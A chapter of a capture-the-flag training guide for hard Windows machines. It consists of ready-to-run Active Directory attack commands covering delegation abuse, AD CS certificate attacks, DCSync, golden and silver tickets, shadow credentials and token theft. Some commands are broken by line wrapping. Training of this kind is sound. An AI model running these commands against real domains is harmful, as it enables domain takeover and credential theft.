[◀ Prev: Medium Windows Machines](09-medium-machines.md) · [🏠 Index](README.md) · [Next: Insane Windows Machines ▶](11-insane-machines.md)

---

# 10 · Hard Windows Machines

### Hard Windows Machine Mindset

Hard Windows machines require 3-4 step chains with non-obvious thinking. Active Directory is always present and deeply misconfigured in subtle ways. BloodHound will show you paths, but you must know how to execute each edge type. Expect delegation attacks (unconstrained, constrained, RBCD), AD CS certificate abuse, complex ACL chains, or custom service exploitation. Research the specific software versions you find. Look at every user account's attributes and privileges.

## 10.1 Kerberos Delegation Attacks

### Unconstrained Delegation

```bash
# Find computers with unconstrained delegation
Get-DomainComputer -Unconstrained | select dnshostname,useraccountcontrol
# (impacket) findDelegation.py domain.local/user:pass -dc-ip $TARGET

# If you compromise a host with unconstrained delegation:
# Coerce DC authentication to that host using SpoolSample / Petitpotam

# On the unconstrained delegation host — monitor for incoming tickets
.\Rubeus.exe monitor /interval:5 /nowrap

# Coerce DC to authenticate to us (from Kali)
python3 PetitPotam.py -u user -p pass -d domain.local UNCONSTRAINED_HOST DC_IP
python3 SpoolSample.py DC_IP UNCONSTRAINED_HOST

# Rubeus captures incoming TGT — inject it
.\Rubeus.exe ptt /ticket:BASE64_TICKET

# Now run DCSync or access DC
mimikatz.exe 'lsadump::dcsync /domain:domain.local /user:krbtgt'
```

### Constrained Delegation

```bash
# Find users/computers with constrained delegation
Get-DomainUser -TrustedToAuth | select cn,msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select dnshostname,msds-allowedtodelegateto

# Attack: request TGS for target service impersonating a privileged user

# From Windows (Rubeus)
.\Rubeus.exe s4u /user:svcuser /password:pass /domain:domain.local \
  /msdsspn:'cifs/dc01.domain.local' /impersonateuser:Administrator /ptt

# From Kali (impacket)
impacket-getST -spn 'cifs/dc01.domain.local' -impersonate Administrator \
  -dc-ip $TARGET domain.local/svcuser:pass
export KRB5CCNAME=Administrator.ccache
impacket-secretsdump -k -no-pass domain.local/Administrator@dc01.domain.local
```

### Resource-Based Constrained Delegation (RBCD)

```bash
# Prerequisites: GenericWrite on a computer account OR can create new computer accounts

# Step 1: Create a new computer account (need to be able to add computers)
impacket-addcomputer domain.local/user:pass -dc-ip $TARGET -computer-name FAKE\$ -
computer-pass 'FakePass123!'

# Step 2: Set RBCD — configure target computer to trust our fake computer
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList
'O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-...-FAKEMACHINESID)'
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer TARGETCOMPUTER | Set-DomainObject -Set @{'msds-
allowedtoactonbehalfofotheridentity'=$SDBytes}

# Step 3: Request service ticket impersonating Domain Admin
impacket-getST -spn 'cifs/TARGETCOMPUTER.domain.local' -impersonate Administrator \
  -dc-ip $TARGET domain.local/FAKE\$:FakePass123!
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass domain.local/Administrator@TARGETCOMPUTER.domain.local
```

## 10.2 Active Directory Certificate Services (AD CS)

> **Note:** AD CS attacks are extremely common on Hard/Insane HTB Windows machines. Run certipy find first to enumerate the CA and certificate templates. ESC1 is the most common — misconfigured template allows low-priv user to request cert for any domain user including Domain Admin.

### ESC1 — Misconfigured Certificate Template

```bash
# Enumerate AD CS from Kali
certipy find -username user@domain.local -password pass -dc-ip $TARGET
certipy find -username user@domain.local -password pass -dc-ip $TARGET -vulnerable -
text

# ESC1 indicators:
# - CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT = 1
# - Low-privilege group can enroll (Domain Users, Authenticated Users)
# - Client Authentication EKU present

# Exploit ESC1 — request cert as Domain Admin
certipy req -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -template 'VulnTemplate' -upn 'administrator@domain.local'
# Creates administrator.pfx

# Authenticate with certificate -> get NTLM hash
certipy auth -pfx administrator.pfx -domain domain.local -username Administrator -dc-ip
$TARGET
# Outputs: NT hash for Administrator

# Use hash for PTH
evil-winrm -i $TARGET -u Administrator -H 'NT_HASH'
impacket-psexec domain.local/Administrator@$TARGET -hashes ':NT_HASH'
```

### ESC2 — Any Purpose or No EKU

```bash
# ESC2: Template allows Any Purpose EKU or has no EKU
# Same exploitation as ESC1 if enrollee supplies subject

# ESC2 without subject supply: use cert for NTLM relay via PKINIT
certipy req -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -template 'VulnTemplate2'
certipy auth -pfx user.pfx -domain domain.local -dc-ip $TARGET
```

### ESC4 — Vulnerable Certificate Template ACL

```bash
# ESC4: Current user has Write rights on a certificate template
# Modify the template to be ESC1-exploitable

certipy template -username user@domain.local -password pass -dc-ip $TARGET \
  -template 'VulnTemplate' -save-old
# Modifies template to allow enrollee to supply subject

# Then exploit as ESC1
certipy req -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -template 'VulnTemplate' -upn 'administrator@domain.local'

# Restore old template
certipy template -username user@domain.local -password pass -dc-ip $TARGET \
  -template 'VulnTemplate' -configuration VulnTemplate.json
```

### ESC8 — NTLM Relay to AD CS HTTP Enrollment

```bash
# ESC8: AD CS web enrollment (certsrv) does not enforce HTTPS/NTLM relay protection
# Relay NTLM auth from DC to certsrv to get DC certificate

# Step 1: Start impacket relay targeting AD CS
impacket-ntlmrelayx -t http://CA_IP/certsrv/certfnsh.asp -smb2support \
  --adcs --template 'DomainController'

# Step 2: Coerce DC auth (PetitPotam)
python3 PetitPotam.py -u user -p pass LHOST DC_IP

# Step 3: ntlmrelayx captures a DC certificate -> base64 encoded .pfx

# Step 4: Authenticate with DC cert to get NTLM hash (DCSync follows)
certipy auth -pfx dc.pfx -domain domain.local -dc-ip $TARGET
impacket-secretsdump -just-dc-ntlm domain.local/DC\$@$TARGET -hashes ':NT_HASH'
```

## 10.3 Golden and Silver Tickets

### Golden Ticket (requires krbtgt hash)

```bash
# Step 1: Get krbtgt hash (requires DCSync rights)
impacket-secretsdump -just-dc-user krbtgt domain.local/Administrator:pass@$TARGET
# OR mimikatz: lsadump::dcsync /domain:domain.local /user:krbtgt

# Step 2: Get Domain SID
impacket-lookupsid domain.local/user:pass@$TARGET | grep 'Domain SID'
# OR: Get-DomainSID (PowerView)

# Step 3: Create Golden Ticket
# From Kali (impacket ticketer)
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain domain.local
Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass domain.local/Administrator@dc01.domain.local

# From Windows (mimikatz)
mimikatz.exe 'kerberos::golden /user:Administrator /domain:domain.local /sid:S-1-5-21-
... /krbtgt:HASH /ptt' exit
klist # verify ticket
```

### Silver Ticket (service-specific, harder to detect)

```bash
# Silver Ticket: forged TGS for specific service — no DC needed
# Need: target machine account NTLM hash, domain SID

# From Windows (mimikatz)
mimikatz.exe 'kerberos::golden /user:Administrator /domain:domain.local \
  /sid:S-1-5-21-... /target:server.domain.local /service:cifs \
  /rc4:MACHINE_ACCOUNT_HASH /ptt' exit

# From Kali (impacket ticketer)
impacket-ticketer -nthash MACHINE_HASH -domain-sid S-1-5-21-... \
  -domain domain.local -spn cifs/server.domain.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-smbclient -k -no-pass server.domain.local
```

## 10.4 Shadow Credentials

```bash
# If you have GenericWrite/GenericAll on a computer or user account:
# Add Key Credentials attribute -> get Kerberos auth without password

# From Kali (certipy)
certipy shadow auto -username user@domain.local -password pass \
  -dc-ip $TARGET -account targetaccount
# Returns NT hash for targetaccount

# Manual steps:
# Step 1: Add key credential
certipy shadow add -username user@domain.local -password pass \
  -dc-ip $TARGET -account targetaccount

# Step 2: Authenticate with generated .pfx
certipy auth -pfx targetaccount.pfx -dc-ip $TARGET

# From Windows (Whisker)

.\Whisker.exe add /target:targetaccount /domain:domain.local /dc:DC_IP
# Then use Rubeus to authenticate
.\Rubeus.exe asktgt /user:targetaccount /certificate:BASE64_CERT /password:CERT_PASS
/domain:domain.local /dc:DC_IP /ptt
```

## 10.5 Token Manipulation — Hard Level

```bash
# Detailed token abuse beyond basic SeImpersonate

# List all tokens accessible (requires SeDebugPrivilege)
.\incognito.exe list_tokens -u

# Steal specific token
.\incognito.exe execute -c 'DOMAIN\Administrator' cmd.exe

# Metasploit incognito
# load incognito
# list_tokens -u
# impersonate_token 'DOMAIN\Administrator'

# Manual token duplication (C#/PowerShell)
# Used in custom service exploitation on Hard machines

# Check process tokens for high-priv processes
Get-Process | Where-Object {$_.Name -ne 'Idle' -and $_.Name -ne 'System'} | \
  ForEach-Object {
    $handle = [System.Diagnostics.Process]::GetProcessById($_.Id)
    Write-Output "$($_.Name) ($($_.Id)) - $($handle.StartInfo.UserName)"
  }
```

---

[◀ Prev: Medium Windows Machines](09-medium-machines.md) · [🏠 Index](README.md) · [Next: Insane Windows Machines ▶](11-insane-machines.md)
